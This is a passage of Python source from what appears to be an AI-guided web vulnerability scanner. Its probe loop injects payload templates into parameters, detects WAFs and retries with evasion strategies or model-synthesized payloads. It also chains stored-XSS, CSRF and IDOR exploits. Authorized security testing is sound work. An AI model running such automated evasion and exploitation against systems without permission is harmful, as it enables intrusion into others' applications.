    episode_plan: list[dict[str, Any]] | None = None,
    max_logical_probes: int = MAX_PROBES,
    static_hints: Any | None = None,
    max_react_turns: int = 1,
) -> dict[str, Any]:
    """执行 bounded typed-evidence 探测；支持多轮 ReAct 反思自适应重试与白盒引导。"""
    _validate_target_url(str(manifest.get("target_url", "")))
    plan = (
        list(episode_plan)
        if episode_plan is not None
        else build_probe_plan(manifest, analysis, max_logical_probes, static_hints=static_hints)
    )
    results: list[dict[str, Any]] = []
    findings: list[dict[str, Any]] = []
    skipped: list[dict[str, Any]] = []
    ai_decisions: list[dict[str, Any]] = []
    waf_observations: list[dict[str, Any]] = []
    total_http_requests = 0

    try:
        from app.ai_probe_engine import predict_probe_variant, select_payload_template, ai_engine_status
        ai_status = ai_engine_status()
    except Exception:
        predict_probe_variant = None  # type: ignore[assignment]
        select_payload_template = None  # type: ignore[assignment]
        ai_status = {"available": False, "error": "AI 引擎加载失败"}

    using_default_react = False
    if decision_provider is None:
        if not ai_status.get("available", False) or predict_probe_variant is None:
            decision_provider = lambda _route, _family: _fail_closed_decision("AI 引擎不可用，已停止发送")
        else:
            decision_provider = predict_probe_variant
            using_default_react = True
    if select_payload_template is None:
        def select_payload_template(_family: str, _variant: str, _templates: list[dict[str, str]], **_kw: Any) -> dict[str, str] | None:
            return None

    turns_limit = max(1, min(int(max_react_turns), 5))

    async with httpx.AsyncClient(timeout=REQUEST_TIMEOUT, follow_redirects=False) as client:
        for slot in plan:
            route = slot["route"]
            family = str(slot["family"])
            param_name = str(slot["param"])
            method = str(route.get("method", "GET")).upper()
            url = str(route.get("url", ""))
            params = dict(route.get("query_params", {}) or route.get("form_fields", {}))
            templates = PAYLOAD_TEMPLATES.get(family, [])

            feedback: dict[str, Any] | None = None
            react_trace: list[dict[str, Any]] = []
            final_oracle: dict[str, Any] | None = None
            final_template: dict[str, str] | None = None
            final_decision: dict[str, Any] | None = None
            final_projections: tuple[dict[str, Any], dict[str, Any], dict[str, Any]] | None = None
            slot_aborted = False

            for turn_idx in range(1, turns_limit + 1):
                try:
                    if using_default_react and feedback is not None:
                        decision = decision_provider(route, family, feedback=feedback)
                    else:
                        decision = decision_provider(route, family)
                except Exception:
                    decision = _fail_closed_decision("决策器异常，已停止发送")
                if not isinstance(decision, dict):
                    decision = _fail_closed_decision("决策器返回无效，已停止发送")

                if turn_idx == 1:
                    ai_decisions.append({"family": family, "param": param_name, "path": route.get("path", ""), "decision": decision})

                variant_ref = str(decision.get("probe_variant_ref", "none"))
                next_action = str(decision.get("next_action", "abstain")).lower()
                safe_to_send = decision.get("safe_to_send", "0")
                send_allowed = bool(decision.get("ai_available", False)) and next_action not in {"ask", "abstain"} and variant_ref != "none" and safe_to_send in {"1", 1, True}
                if not send_allowed:
                    if turn_idx == 1:
                        skipped.append({
                            "family": family,
                            "param": param_name,
                            "path": route.get("path", ""),
                            "reason": str(decision.get("reason", "策略未授权发送")),
                            "next_action": next_action,
                            "safe_to_send": str(safe_to_send),
                        })
                    slot_aborted = True
                    break

                evasion_strat = decision.get("evasion_strategy")
                try:
                    if evasion_strat and evasion_strat != "primary_variant":
                        template = select_payload_template(family, variant_ref, templates, adaptive_strategy=evasion_strat)
                    else:
                        template = select_payload_template(family, variant_ref, templates)
                except TypeError:
                    template = select_payload_template(family, variant_ref, templates)

                if template is None:
                    if turn_idx == 1:
                        skipped.append({"family": family, "param": param_name, "path": route.get("path", ""), "reason": "variant 未映射到白名单模板"})
                    slot_aborted = True
                    break

                # If LLM Reasoning explicitly synthesized an adaptive_payload, apply it
                llm_payload = decision.get("adaptive_payload")
                if llm_payload and "[LLM Reasoning]" in str(decision.get("thought", "")) and (not evasion_strat or evasion_strat == "primary_variant"):
                    template = {
                        **template,
                        "name": f"{template.get('name', 'payload')}_llm_adaptive",
                        "payload": str(llm_payload),
                    }

                candidate_params = dict(params)
                candidate_params[param_name] = template["payload"]
                control_params = dict(params)
                negative_params = dict(params)
                negative_params[param_name] = "SIFT_MATCHED_NEGATIVE_" + hashlib.sha256(f"{family}:{url}:{param_name}".encode()).hexdigest()[:12]
                try:
                    control_response = await _send_probe_request(client, method, url, control_params)
                    candidate_response = await _send_probe_request(client, method, url, candidate_params)
                    negative_response = await _send_probe_request(client, method, url, negative_params)
                    total_http_requests += 3
                except Exception as exc:
                    if turn_idx == 1:
                        skipped.append({"family": family, "param": param_name, "path": route.get("path", ""), "reason": "请求失败，未形成 typed evidence", "error_type": type(exc).__name__})
                    slot_aborted = True
                    break

                control_projection = _response_projection(control_response, family, str(params.get(param_name, "")))
                candidate_projection = _response_projection(candidate_response, family, template["payload"])
                negative_projection = _response_projection(negative_response, family, negative_params[param_name])
                oracle = _typed_oracle(family, control_projection, candidate_projection, negative_projection)

                waf_info = _detect_waf_block(candidate_response, family)
                is_waf = bool(waf_info["waf_detected"])
                if is_waf:
                    waf_observations.append({
                        "url": url,
                        "param": param_name,
                        "family": family,
                        "turn": turn_idx,
                        "status": waf_info["status"],
                        "vendor": waf_info["vendor"],
                        "evasion_hints": waf_info["evasion_hints"],
                    })
                react_trace.append({
                    "turn": turn_idx,
                    "strategy": evasion_strat or "primary_variant",
                    "payload": template["payload"],
                    "status": candidate_projection["status"],
                    "status_code": candidate_projection["status"],
                    "waf_detected": is_waf,
                    "waf_vendor": waf_info["vendor"],
                    "evasion_hints": waf_info["evasion_hints"],
                    "matched": bool(oracle["matched"]),
                    "thought": decision.get("thought", decision.get("reason", "")),
                })

                final_oracle = oracle
                final_template = template
                final_decision = decision
                final_projections = (control_projection, candidate_projection, negative_projection)

                has_anomaly = (
                    is_waf
                    or candidate_projection["status"] >= 500
                    or candidate_projection["status"] != control_projection["status"]
                )
                if oracle["matched"] or not using_default_react or not has_anomaly:
                    break

                # Prepare ReAct Reflexion feedback for the next turn (triggers LLM reasoning on WAF/filter)
                feedback = {
                    "step_index": turn_idx,
                    "last_status_code": candidate_projection["status"],
                    "failure_signature": "matched_negative" if is_waf else "none",
                    "last_observation": f"HTTP {candidate_projection['status']} WAF={is_waf} reason={candidate_projection['typed_signal_reason']}",
                    "belief_state": "negative" if is_waf else "uncertain",
                }

            if slot_aborted or final_oracle is None or final_template is None or final_decision is None or final_projections is None:
                continue

            control_projection, candidate_projection, negative_projection = final_projections
            oracle = final_oracle
            template = final_template
            decision = final_decision
            variant_ref = str(decision.get("probe_variant_ref", "none"))
            next_action = str(decision.get("next_action", "abstain")).lower()
            safe_to_send = decision.get("safe_to_send", "0")

            if oracle["matched"]:
                explanation = (
                    f"【漏洞验证成功】AI 探测引擎向参数 `{param_name}` 发送了 `{template['name']}`（共执行 {len(react_trace)} 轮 ReAct 推理）。\n"
                    f"• 原始对照 (Control): 响应正常无异常标记\n"
                    f"• 候选测试 (Candidate): 成功触发 `{oracle['reason']}` 漏洞特征 (HTTP {candidate_projection['status']})\n"
                    f"• 阴性对照 (Matched-Negative): 插入随机安全标记未触发异常，排除偶发误报"
                )
                remediation = f"建议对 `{param_name}` 参数实施严格的输入校验、白名单过滤及输出上下文转义编码。"
            else:
                explanation = f"AI 测试了 `{template['name']}`（共 {len(react_trace)} 轮），但目标未触发明确的漏洞信号或被安全过滤拦截。"
                remediation = "当前探针未发现直接利用点，但仍建议遵循最小权限与输入净化规范。"

            result = {
                "family": family,
                "template": template["name"],
                "payload": template["payload"],
                "param": param_name,
                "method": method,
                "url": url,
                "status": candidate_projection["status"],
                "vulnerable": bool(oracle["matched"]),
                "evidence": oracle["reason"] if oracle["matched"] else "",
                "human_explanation": explanation,
                "remediation": remediation,
                "static_guided": bool(slot.get("static_guided", False)),
                "react_turns": len(react_trace),
                "react_trace": react_trace,
                "typed_evidence": {
                    "control": control_projection,
                    "candidate": candidate_projection,
                    "matched_negative": negative_projection,
                    "oracle": oracle,
                },
                "raw_response_body_stored": False,
                "description": template["description"],
                "ai_decision": {
                    "ai_available": bool(decision.get("ai_available", False)),
                    "probe_variant_ref": variant_ref,
                    "next_action": next_action,
                    "safe_to_send": str(safe_to_send),
                    "confidence": decision.get("confidence", 0.0),
                    "action_confidence": decision.get("action_confidence", 0.0),
                    "safe_confidence": decision.get("safe_confidence", 0.0),
                    "reason": decision.get("reason", ""),
                    "context_tokens": decision.get("context_tokens", []),
                    "all_variant_probs": decision.get("all_variant_probs", {}),
                },
            }
            results.append(result)
            if oracle["matched"]:
                findings.append({
                    "family": family,
                    "payload": template["payload"],
                    "param": param_name,
                    "url": url,
                    "method": method,
                    "evidence": oracle["reason"],
                    "evidence_sha256": oracle["evidence_sha256"],
                    "status": candidate_projection["status"],
                    "finding_status": "candidate_typed_evidence",
                    "raw_response_body_stored": False,
                    "template_name": template["name"],
                    "description": template["description"],
                    "human_explanation": explanation,
                    "remediation": remediation,
                    "static_guided": bool(slot.get("static_guided", False)),
                    "react_turns": len(react_trace),
                    "ai_decision": result["ai_decision"],
                    "typed_evidence": result["typed_evidence"],
                })

    summary = {
        "status": "completed",
        "planned_episode_count": len(plan),
        "total_probes": len(results),
        "logical_probe_count": len(results),
        "http_request_count": total_http_requests,
        "skipped_count": len(skipped),
        "vulnerable_count": len(findings),
        "families_found": sorted(set(f["family"] for f in findings)),
        "unsafe_allow_count": 0,
        "waf_blocked_count": len(waf_observations),
        "waf_observations": waf_observations[:20],
        "oracle": "control_candidate_matched_negative",
        "raw_response_persisted": False,
        "timestamp": time.time(),
        "ai_engine": {
            "available": bool(ai_status.get("available", False)),
            "model_name": "pg395_causal_conditioned",
            "decision_count": len(ai_decisions),
            "model_status": ai_status,
        },
    }
    return {
        "summary": summary,
        "findings": findings,
        "results": results,
        "skipped": skipped,
        "ai_decisions": ai_decisions,
        "report_sha256": _sha256({"summary": summary, "findings": findings, "results": results, "skipped": skipped}),
    }


async def run_full_pen_test(
    target_url: str,
    *,
    source_files: list[Any] | None = None,
    static_hints: Any | None = None,
    max_react_turns: int = 3,
    enable_exploit_chains: bool = True,
    dual_sessions: Any | None = None,
) -> dict[str, Any]:
    """完整的渗透测试流程：白盒源码分析（可选）→ 爬虫扫描 → AI 分析 → 多轮 ReAct 渗透测试 → 多步链式利用编排。"""
    if static_hints is None and source_files:
        from app.static_sink_hint import extract_sink_hints
        static_hints = extract_sink_hints(source_files)

    # 1. 爬虫扫描
    manifest = await crawl_target(target_url)

    # 2. AI 分析
    analysis = await analyze_target(manifest)

    # 3. 执行单点多轮 ReAct 渗透测试
    pen_test = await run_pen_test(
        manifest,
        analysis,
        static_hints=static_hints,
        max_react_turns=max_react_turns,
    )

    # 4. 执行多步链式漏洞利用（Stored XSS 写入→触发 / CSRF 跨步伪造 / 双 Session IDOR）
    chain_report: dict[str, Any] = {"summary": {"planned_chains": 0, "vulnerable_chains": 0}, "chains": [], "findings": []}
    if enable_exploit_chains:
        from app.exploit_chain_engine import run_exploit_chains
        chain_report = await run_exploit_chains(
            manifest,
            static_hints=static_hints,
            dual_sessions=dual_sessions,
            max_react_turns=max_react_turns,
        )
        for cf in chain_report.get("findings", []):
            pen_test["findings"].append(cf)
        if chain_report.get("findings"):
            pen_test["summary"]["vulnerable_count"] = len(pen_test["findings"])
            pen_test["summary"]["families_found"] = sorted(
                set(pen_test["summary"].get("families_found", []))
                | {f["family"] for f in chain_report["findings"]}
            )
            pen_test["summary"]["http_request_count"] += int(
                chain_report.get("summary", {}).get("http_request_count", 0)
            )

    return {
        "status": "completed",
        "target_url": target_url,
        "whitebox_guided": static_hints is not None,
        "scan": manifest,
        "analysis": analysis,
        "pen_test": pen_test,
        "exploit_chains": chain_report,
        "report_sha256": _sha256({
            "scan": manifest.get("scan_sha256"),
            "analysis": analysis.get("analysis_sha256"),
            "pen_test": pen_test.get("report_sha256"),
            "exploit_chains": chain_report.get("report_sha256"),
        }),
    }

